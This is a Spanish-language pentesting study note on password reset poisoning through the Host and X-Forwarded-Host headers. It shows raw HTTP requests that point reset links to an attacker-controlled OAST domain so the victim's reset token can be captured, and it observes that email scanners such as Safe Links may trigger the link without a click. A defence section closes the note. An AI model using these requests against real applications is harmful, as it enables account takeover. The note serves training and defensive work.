---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/Host-Header
Descripción: "El Password Reset Poisoning es de los host header attacks más rentables: termina en account takeover"
Fecha de actualización: 2026-12-18
Nota previa: "[[07 - Bypass de autenticación por Host Header]]"
Nota siguiente: "[[09 - Web Cache Poisoning por Host Header]]"
Area: "[[HTTP Misconfigurations.base|HTTP Misconfigurations]]"
---

El **Password Reset Poisoning** es de los host header attacks más rentables: termina en <mark style="background: #FFB86CA6;">**account takeover**</mark>. Nace cuando la aplicación construye el **enlace de reset de contraseña** usando el `Host` de la petición. Complementa al [[07 - Reset de contraseña vulnerable|reset de contraseña vulnerable]] del módulo de autenticación — aquí el vector de manipulación es la cabecera `Host`.

# Identificación: ¿usa la app el `Host` para enlaces absolutos?

El primer paso de cualquier host header attack: manipular el `Host` y ver si la respuesta cambia. <mark style="background: #ADCCFFA6;">Si la aplicación genera **enlaces absolutos** en algún sitio, es candidata</mark>. Al enviar `Host: evil.htb`, se observa que los `<link>`/`<script>` de la página se construyen con ese dominio:

```http
GET /profile.php HTTP/1.1
Host: evil.htb
→  <link href="http://evil.htb/style.css">   ← el Host se refleja en enlaces absolutos
```

Por sí solo esto **no** es explotable: el servidor rechaza `Host` con caracteres especiales (no hay XSS directo), y sin [[09 - Web Cache Poisoning por Host Header|cache poisoning]] no puedes forzar el navegador de la víctima a mandar un `Host` manipulado. Pero hay un flujo donde **tú** controlas la petición: el **reset de contraseña**.

# Explotación: robar el token de reset → ATO

La app envía por email un enlace de reset con un **token**. Si construye ese enlace con el `Host`, envías la petición de reset **con el email de la víctima** y un `Host` que apunta a **tu** dominio:

```mermaid
sequenceDiagram
    participant A as Atacante
    participant S as Servidor
    participant V as Víctima (admin)
    A->>S: POST /reset.php (email=admin@target.htb, Host: attacker.oast.me)
    S->>V: Email con enlace http://attacker.oast.me/reset?token=SECRETO
    V->>A: (clic) GET /reset?token=SECRETO  ← el token llega a TU dominio
    A->>S: Uso el token para fijar la contraseña del admin
    Note over A,S: Cuenta del admin tomada
```

El enlace del email apunta a tu dominio, así que <mark style="background: #8000E1A6;">cuando la víctima hace clic, su token de reset viaja a tu servidor</mark>. Con él, reseteas su contraseña y entras.

# Toolkit de exfiltración OOB

Para capturar el callback se usa un servicio de **interacción out-of-band**:

| Herramienta | Nota |
| - | - |
| **Interactsh** (ProjectDiscovery) | `interactsh-client` o [app.interactsh.com](https://app.interactsh.com); dominio OAST desechable |
| **Burp Collaborator** | Integrado en Burp Pro; el estándar en engagements |
| **webhook.site / canarytokens** | Rápidos para PoC públicos |

```http
POST /reset.php HTTP/1.1
Host: cvv0abc.oast.me            ← tu dominio Interactsh/Collaborator
Content-Type: application/x-www-form-urlencoded

email=admin@httpattacks.htb
```

Se consulta el log del servicio OOB y aparece el `GET /reset?token=...` con el token de la víctima.

> [!important] Variante imprescindible: `X-Forwarded-Host`
> Si el `Host` está validado (allowlist), <mark style="background: #FF5582A6;">prueba `X-Forwarded-Host: attacker.oast.me`</mark>: muchas apps construyen el enlace con la override header sin validarla. También funcionan a veces el `Host` duplicado o inyectar el dominio malicioso en un subdominio/puerto. Repasa las técnicas de [[06 - Introducción a los Host Header Attacks#Cuando no puedes tocar el `Host` directamente (evasión)|inyección de Host]].


> [!danger]+ El clic puede no hacer falta: los escáneres de correo abren los enlaces por ti
> La objeción estándar a este ataque —"necesita interacción de la víctima"— se ha quedado obsoleta, y es la mejora más valiosa de esta nota. <mark style="background: #ADCCFFA6;">Las suites de seguridad de correo corporativo inspeccionan las URLs de cada mensaje **antes de entregarlo**</mark>.
>
> Microsoft lo documenta sin ambigüedad para **Safe Links** de Defender for Office 365: *"As long as Safe Links protection is turned on, URLs are scanned prior to message delivery, regardless of whether the URLs are rewritten or not."* Y sobre qué pasa con una URL desconocida: *"URLs that don't have a valid reputation are **detonated** asynchronously in the background."*
>
> <mark style="background: #FFB86CA6;">Tu dominio de Collaborator o Interactsh **no tiene reputación por definición**</mark>: cae exactamente en esa rama. Es decir, el propio control de seguridad del objetivo es quien recorre el enlace envenenado.
>
> **Lo que sí y lo que no está confirmado.** La documentación de Microsoft **no dice** si "detonar" implica hacer una petición HTTP a la URL, ni si sigue redirecciones; solo habla de comprobación contra listas de reputación y usa "detonated" sin definirlo. Lo que sí hay es un patrón reportado de forma recurrente por administradores: *magic links* y enlaces de un solo uso que llegan al usuario <mark style="background: #FFB8EBA6;">ya consumidos</mark>. Eso es comportamiento consistente con un `GET` previo, pero es evidencia anecdótica, no documentación.
>
> **Cómo lo usas en la práctica:** no asumas el clic y no asumas la ausencia de clic — **mide**. Lanza el reset con tu dominio OOB y mira si llega una interacción antes de que nadie pueda haber pulsado nada. Si llega, tienes un ATO **sin interacción del usuario**, y eso cambia la severidad del informe de media a crítica. Si no llega, sigues teniendo el ataque con clic.
>
> **Para el lado defensivo, la lección es incómoda**: el reset por `GET` idempotente es frágil por diseño. La corrección robusta es que el enlace lleve a una **página que exija una acción** (un botón que haga `POST`), de modo que ningún escáner pueda consumir el token al recorrer la URL.
> [!warning] Y cuando el clic sí hace falta, tampoco es gran obstáculo
> Si el escáner de correo no recorre el enlace, la víctima tiene que **pulsarlo**. Parece una limitación, pero los emails de reset son **HTML** y ocultan el destino real tras el texto del botón — la víctima no ve el dominio envenenado hasta después de pulsar, y para entonces el token ya está robado. En un lab HTB sin acceso a email, el enlace se "ve" enviando la petición y observando la respuesta; el callback se captura en el vhost local (`interactsh.local/log`).

# Defensa

La correcta: <mark style="background: #FF5582A6;">**no** derivar el dominio del `Host`</mark>. El enlace de reset debe construirse con un dominio **hardcodeado en configuración**, o validar el `Host`/`X-Forwarded-Host` contra una **allowlist** estricta. Además, atar el token a la sesión/usuario y caducarlo rápido reduce la ventana de robo. El resto de prevención de Host Header, en [[11 - Detección, herramientas y prevención de Host Header Attacks]].

## Referencias

- [PortSwigger — Password reset poisoning](https://portswigger.net/web-security/host-header/exploiting#password-reset-poisoning)
- [Interactsh (ProjectDiscovery)](https://github.com/projectdiscovery/interactsh)
- [Microsoft Learn — Safe Links in Microsoft Defender for Office 365](https://learn.microsoft.com/en-us/defender-office-365/safe-links-about) (rev. 2026-12-05) — de aquí salen las dos citas sobre escaneo previo a la entrega y detonación de URLs sin reputación
